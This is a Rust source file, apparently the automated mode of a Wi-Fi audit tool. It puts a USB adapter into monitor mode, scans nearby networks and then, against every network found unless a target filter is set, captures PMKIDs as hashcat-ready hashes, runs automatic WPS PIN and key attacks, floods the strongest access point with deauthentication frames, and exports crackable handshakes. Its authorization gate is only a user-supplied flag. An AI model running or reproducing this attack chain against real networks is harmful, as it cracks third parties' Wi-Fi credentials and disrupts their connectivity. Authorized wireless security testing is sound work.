use atlas_core::{
    build_report, scan_capture, AccessPoint, Authorization, AuthorizationBasis, Band,
    CapabilityFlags, MacAddr, PmfState, Security as AtlasSecurity, Ssid, WpsInfo,
};
use std::collections::HashMap;
use std::error::Error;
use std::fs;
use std::path::PathBuf;
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use wifikit::adapter::{AdapterManager, AdapterRole};
use wifikit::attacks::dos::{DosAttack, DosParams, DosType};
use wifikit::attacks::pmkid::{filter_eligible_targets, PmkidAttack, PmkidParams};
use wifikit::attacks::wps::{filter_wps_targets, WpsAttack, WpsAttackType, WpsParams};
use wifikit::core::adapter::scan_adapters;
use wifikit::engine::export::{export_all, format_hc22000_pmkid};
use wifikit::pipeline::FrameGate;
use wifikit::protocol::ieee80211::Security as WkSecurity;
use wifikit::scanner::{ScanConfig, Scanner};
use wifikit::store::ap::WpsState as WkWpsState;
use wifikit::store::{Ap as WkAp, FrameStore};

#[derive(Debug, Clone)]
pub struct AutoOptions {
    pub authorized: bool,
    pub scope: String,
    pub written_permission: bool,
    pub output: PathBuf,
    pub scan_seconds: u64,
    pub dwell_ms: u64,
    pub target: Option<String>,
    pub pmkid_timeout_secs: u64,
    pub wps_timeout_secs: u64,
    pub deauth_seconds: u64,
    pub skip_pmkid: bool,
    pub skip_wps: bool,
    pub skip_deauth: bool,
}

pub fn map_security(security: WkSecurity) -> AtlasSecurity {
    match security {
        WkSecurity::Open => AtlasSecurity::Open,
        WkSecurity::Wep => AtlasSecurity::Wep,
        WkSecurity::Wpa => AtlasSecurity::Wpa,
        WkSecurity::Wpa2 => AtlasSecurity::Wpa2,
        WkSecurity::Wpa3 => AtlasSecurity::Wpa3,
        WkSecurity::Wpa2Enterprise | WkSecurity::Wpa3Enterprise => AtlasSecurity::Enterprise,
        WkSecurity::Owe => AtlasSecurity::Wpa3,
    }
}

pub fn map_ap(ap: &WkAp) -> AccessPoint {
    let pmf = if let Some(rsn) = &ap.rsn {
        if rsn.mfp_required {
            PmfState::Required
        } else if rsn.mfp_capable {
            PmfState::Capable
        } else {
            PmfState::Disabled
        }
    } else if matches!(ap.security, WkSecurity::Open | WkSecurity::Wep) {
        PmfState::Unknown
    } else {
        PmfState::Disabled
    };
    let wps_enabled = !matches!(ap.wps_state, WkWpsState::None) || ap.wps_version != 0;
    let wps = WpsInfo {
        enabled: wps_enabled,
        version: if ap.wps_version != 0 {
            Some(format!("{}.0", ap.wps_version))
        } else {
            None
        },
        configured: match ap.wps_state {
            WkWpsState::None => None,
            WkWpsState::Configured => Some(true),
            WkWpsState::NotConfigured => Some(false),
        },
        locked: wps_enabled.then_some(ap.wps_locked),
    };
    let capabilities = CapabilityFlags {
        privacy: ap.capability & 0x0010 != 0,
        short_slot_time: ap.capability & 0x0400 != 0,
        radio_measurement: ap.capability & 0x1000 != 0,
        spectrum_management: ap.capability & 0x0100 != 0,
    };
    let ssid_bytes = if ap.ssid_raw.is_empty() {
        ap.ssid.as_bytes()
    } else {
        ap.ssid_raw.as_slice()
    };
    AccessPoint {
        bssid: MacAddr::new(ap.bssid.0),
        ssid: Ssid::from_bytes(ssid_bytes),
        channel: ap.channel,
        band: if ap.freq_mhz != 0 {
            Band::from_frequency_mhz(ap.freq_mhz as u32)
        } else {
            Band::from_channel(ap.channel)
        },
        rssi_dbm: Some(ap.rssi),
        security: map_security(ap.security),
        pmf,
        wps,
        capabilities,
        observations: ap.beacon_count.max(1),
        first_seen_unix: None,
        last_seen_unix: None,
        vendor: if ap.vendor.is_empty() {
            None
        } else {
            Some(ap.vendor.clone())
        },
    }
}

fn matches_target(ap: &WkAp, target: &str) -> bool {
    let trimmed = target.trim();
    ap.ssid.eq_ignore_ascii_case(trimmed) || ap.bssid.to_string().eq_ignore_ascii_case(trimmed)
}

pub fn run(opts: AutoOptions) -> Result<(), Box<dyn Error>> {
    let basis = if opts.written_permission {
        AuthorizationBasis::WrittenPermission
    } else {
        AuthorizationBasis::Owned
    };
    let authorization = Authorization::new(opts.scope.clone(), basis, opts.authorized);
    authorization.assert_authorized()?;
    fs::create_dir_all(&opts.output)?;

    println!("== native adapter discovery ==");
    let adapters = scan_adapters()?;
    if adapters.is_empty() {
        return Err("no supported USB Wi-Fi adapter found (T3U/RTL8812BU expected)".into());
    }
    let wanted = adapters
        .iter()
        .position(|adapter| adapter.vid == 0x2357 && adapter.pid == 0x012D)
        .unwrap_or(0);
    let chosen = adapters[wanted].clone();
    println!(
        "Found {} adapter(s); using {} (VID={:#06x} PID={:#06x} chip={} bus={} addr={})",
        adapters.len(),
        chosen.name,
        chosen.vid,
        chosen.pid,
        chosen.chip,
        chosen.bus,
        chosen.address
    );

    let mut manager = AdapterManager::new();
    manager.scan_usb()?;
    let idx = manager
        .adapters()
        .find(|(_, info, _, _)| info.bus == chosen.bus && info.address == chosen.address)
        .map(|(index, _, _, _)| index)
        .unwrap_or(0);

    let store = FrameStore::new();
    let pcap_path = opts.output.join("capture.pcap");
    let gate = FrameGate::new(store.clone(), Some(pcap_path.clone()));
    println!("== driver init + monitor mode ==");
    let shared = manager.open_adapter(idx, gate.clone(), store.clone(), |status| {
        println!("  [driver] {status}");
    })?;
    manager.assign_role(idx, AdapterRole::Scanner);
    println!("Adapter ready in monitor mode. MAC={}", shared.mac());

    println!(
        "== scan: 2.4 + 5 GHz, {} ms/channel, {} s ==",
        opts.dwell_ms, opts.scan_seconds
    );
    let config = ScanConfig {
        dwell_time: Duration::from_millis(opts.dwell_ms.max(50)),
        num_rounds: 0,
        scan_2ghz: true,
        scan_5ghz: true,
        scan_6ghz: false,
        active: true,
        custom_channels: None,
        channel_settle: Duration::from_millis(5),
    };
    let scanner = Arc::new(Scanner::new(config));
    let scanner_thread = {
        let scanner = Arc::clone(&scanner);
        let shared = shared.clone();
        let store = store.clone();
        thread::spawn(move || scanner.run(&shared, &store))
    };
    for second in 1..=opts.scan_seconds.max(1) {
        thread::sleep(Duration::from_secs(1));
        if second == opts.scan_seconds.max(1) || second % 3 == 0 {
            println!(
                "  scan {}/{}s: {} APs, {} frames",
                second,
                opts.scan_seconds.max(1),
                store.ap_count(),
                store.frame_count()
            );
        }
    }
    scanner.stop();
    let _ = scanner_thread.join();
    thread::sleep(Duration::from_millis(250));

    let mut all_aps: Vec<WkAp> = store.get_aps().into_values().collect();
    all_aps.sort_by_key(|ap| std::cmp::Reverse(ap.rssi));
    println!("== discovered {} networks ==", all_aps.len());
    for ap in all_aps.iter().take(15) {
        println!(
            "  {:<28} {} ch{:>3} {:>4} dBm  {:<18} WPS={}",
            if ap.ssid.is_empty() {
                "<hidden>"
            } else {
                &ap.ssid
            },
            ap.bssid,
            ap.channel,
            ap.rssi,
            ap.security.name(),
            !matches!(ap.wps_state, WkWpsState::None)
        );
    }

    let selected_aps: Vec<WkAp> = if let Some(target) = &opts.target {
        let selected: Vec<WkAp> = all_aps
            .iter()
            .filter(|ap| matches_target(ap, target))
            .cloned()
            .collect();
        println!(
            "Target filter {target:?}: {} matching AP(s)",
            selected.len()
        );
        selected
    } else {
        all_aps.clone()
    };

    manager.assign_role(idx, AdapterRole::Attack);

    let mut pmkid_captured = 0u32;
    let mut pmkid_lines: Vec<String> = Vec::new();
    if !opts.skip_pmkid {
        println!("== PMKID phase ==");
        let params = PmkidParams {
            attack_all: true,
            rssi_min_dbm: -90,
            output_prefix: opts.output.join("pmkid").to_string_lossy().to_string(),
            ..PmkidParams::default()
        };
        let targets = filter_eligible_targets(&selected_aps, &params);
        println!("Eligible PMKID targets: {}", targets.len());
        if !targets.is_empty() {
            let attack = PmkidAttack::new(params);
            attack.start(shared.clone(), targets);
            let deadline = Instant::now() + Duration::from_secs(opts.pmkid_timeout_secs.max(1));
            while !attack.is_done() && Instant::now() < deadline {
                thread::sleep(Duration::from_millis(200));
            }
            if !attack.is_done() {
                println!("PMKID timeout; stopping");
                attack.signal_stop();
                for _ in 0..30 {
                    if attack.is_done() {
                        break;
                    }
                    thread::sleep(Duration::from_millis(100));
                }
            }
            let info = attack.info();
            pmkid_captured = info.pmkids_captured;
            println!(
                "PMKID result: captured={} failed={} no_pmkid={} no_response={} elapsed={:?}",
                info.pmkids_captured,
                info.pmkids_failed,
                info.aps_no_pmkid,
                info.aps_no_response,
                info.elapsed
            );
            for result in &info.results {
                println!("  {} {} -> {:?}", result.ssid, result.bssid, result.status);
                if let Some(pmkid) = result.pmkid {
                    pmkid_lines.push(format_hc22000_pmkid(
                        &pmkid,
                        result.bssid.as_bytes(),
                        shared.mac().as_bytes(),
                        &result.ssid,
                    ));
                }
            }
        }
        if !pmkid_lines.is_empty() {
            fs::write(
                opts.output.join("pmkid.hc22000"),
                format!("{}\n", pmkid_lines.join("\n")),
            )?;
            println!("PMKID hashes written: {}", pmkid_lines.len());
        }
    }

    let mut wps_success = 0u32;
    if !opts.skip_wps {
        println!("== WPS phase ==");
        let params = WpsParams {
            attack_type: WpsAttackType::Auto,
            eap_timeout: Duration::from_millis(1500),
            ..WpsParams::default()
        };
        let targets = filter_wps_targets(&selected_aps, -90);
        println!("Eligible WPS targets: {}", targets.len());
        if !targets.is_empty() {
            let attack = WpsAttack::new(params);
            attack.start(shared.clone(), targets);
            let deadline = Instant::now() + Duration::from_secs(opts.wps_timeout_secs.max(1));
            while !attack.is_done() && Instant::now() < deadline {
                thread::sleep(Duration::from_millis(200));
            }
            if !attack.is_done() {
                println!("WPS timeout; stopping");
                attack.signal_stop();
                for _ in 0..30 {
                    if attack.is_done() {
                        break;
                    }
                    thread::sleep(Duration::from_millis(100));
                }
            }
            let info = attack.info();
            wps_success = info.success_count;
            println!(
                "WPS result: success={} pin_found={} psk_found={} attempts={} elapsed={:?}",
                info.success_count,
                info.pin_found.is_some(),
                info.psk_found.is_some(),
                info.attempts,
                info.elapsed
            );
            for result in &info.results {
                println!("  {} {} -> {:?}", result.ssid, result.bssid, result.status);
            }
        }
    }

    let mut deauth_frames = 0u64;
    if !opts.skip_deauth {
        println!("== deauth phase ==");
        if let Some(target) = selected_aps.iter().max_by_key(|ap| ap.rssi) {
            let params = DosParams {
                attack_type: DosType::DeauthFlood,
                duration: Duration::from_secs(opts.deauth_seconds.max(1)),
                max_frames: 32,
                rx_poll_timeout: Duration::from_millis(100),
                ..DosParams::default()
            };
            println!(
                "Deauth flood -> {} {} ch{} for {}s",
                target.ssid, target.bssid, target.channel, opts.deauth_seconds
            );
            let attack = DosAttack::new(params);
            attack.start(shared.clone(), target.clone(), None);
            let deadline = Instant::now() + Duration::from_secs(opts.deauth_seconds + 3);
            while !attack.is_done() && Instant::now() < deadline {
                thread::sleep(Duration::from_millis(100));
            }
            if !attack.is_done() {
                attack.signal_stop();
                for _ in 0..30 {
                    if attack.is_done() {
                        break;
                    }
                    thread::sleep(Duration::from_millis(100));
                }
            }
            let info = attack.info();
            deauth_frames = info.frames_sent;
            println!(
                "Deauth result: frames_sent={} frames_received={} stop_reason={:?}",
                info.frames_sent, info.frames_received, info.stop_reason
            );
        } else {
            println!("Deauth skipped: no target AP");
        }
    }

    let handshakes = store.with_capture_db_read(|db| db.handshakes().to_vec());
    let capture_stats = store.with_capture_db_read(|db| db.stats());
    println!(
        "Captured handshakes in store: {} (crackable={}, pmkid={})",
        handshakes.len(),
        capture_stats.crackable_handshakes,
        capture_stats.pmkid_captures
    );

    let export = if !handshakes.is_empty() {
        let output_str = opts.output.to_string_lossy().to_string();
        let result = export_all(&output_str, "atlas", &handshakes, &HashMap::new())?;
        println!(
            "Exported handshakes: hc22000={} hccapx={} pcap={}",
            result.hc22000_count,
            result.hccapx_count,
            result.pcap_stats.as_ref().map(|s| s.packets).unwrap_or(0)
        );
        Some(result)
    } else {
        None
    };
    let pipeline_stats = gate.stats();
    let pcap_frames = pipeline_stats.pcap_frames_written;
    let pcap_bytes = pipeline_stats.pcap_bytes_written;

    // Release the adapter and close the FrameGate so the pcap is flushed.
    manager.release_all();
    drop(shared);
    drop(gate);
    thread::sleep(Duration::from_millis(400));

    let pcap_scan = if pcap_path.exists() {
        let bytes = fs::read(&pcap_path)?;
        let scan = scan_capture(&bytes)?;
        println!(
            "Capture file {}: {} bytes, {} packets, {} parsed management, {} unique networks from atlas parser",
            pcap_path.display(),
            bytes.len(),
            scan.packets,
            scan.parsed_frames,
            scan.networks.len()
        );
        Some((bytes.len(), scan))
    } else {
        None
    };

    let networks: Vec<AccessPoint> = all_aps.iter().map(map_ap).collect();
    let generated_at_unix = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or(0);
    let report = build_report(networks, vec![], authorization, generated_at_unix)?;
    fs::write(opts.output.join("report.md"), report.to_markdown())?;
    fs::write(opts.output.join("report.json"), report.to_json_pretty()?)?;

    let summary = format!(
        "WiFi Atlas auto summary\n\
         adapter: {} (VID={:#06x} PID={:#06x})\n\
         networks: {}\n\
         frames: {}\n\
         pcap: {} ({} frames, {} bytes)\n\
         pcap_parser_networks: {}\n\
         pmkid_captured: {}\n\
         wps_success: {}\n\
         deauth_frames_sent: {}\n\
         handshakes_in_store: {}\n\
         hc22000_exported: {}\n",
        chosen.name,
        chosen.vid,
        chosen.pid,
        report.summary.networks,
        store.frame_count(),
        pcap_path.display(),
        pcap_frames,
        pcap_bytes,
        pcap_scan
            .as_ref()
            .map(|(_, scan)| scan.networks.len())
            .unwrap_or(0),
        pmkid_captured,
        wps_success,
        deauth_frames,
        handshakes.len(),
        export.as_ref().map(|e| e.hc22000_count).unwrap_or(0)
    );
    fs::write(opts.output.join("auto-summary.txt"), &summary)?;
    println!("{summary}");
    println!(
        "Report: {} | JSON: {}",
        opts.output.join("report.md").display(),
        opts.output.join("report.json").display()
    );
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn maps_wifikit_security_levels() {
        assert_eq!(map_security(WkSecurity::Open), AtlasSecurity::Open);
        assert_eq!(map_security(WkSecurity::Wep), AtlasSecurity::Wep);
        assert_eq!(map_security(WkSecurity::Wpa), AtlasSecurity::Wpa);
        assert_eq!(map_security(WkSecurity::Wpa2), AtlasSecurity::Wpa2);
        assert_eq!(map_security(WkSecurity::Wpa3), AtlasSecurity::Wpa3);
        assert_eq!(
            map_security(WkSecurity::Wpa2Enterprise),
            AtlasSecurity::Enterprise
        );
        assert_eq!(
            map_security(WkSecurity::Wpa3Enterprise),
            AtlasSecurity::Enterprise
        );
        assert_eq!(map_security(WkSecurity::Owe), AtlasSecurity::Wpa3);
    }
}
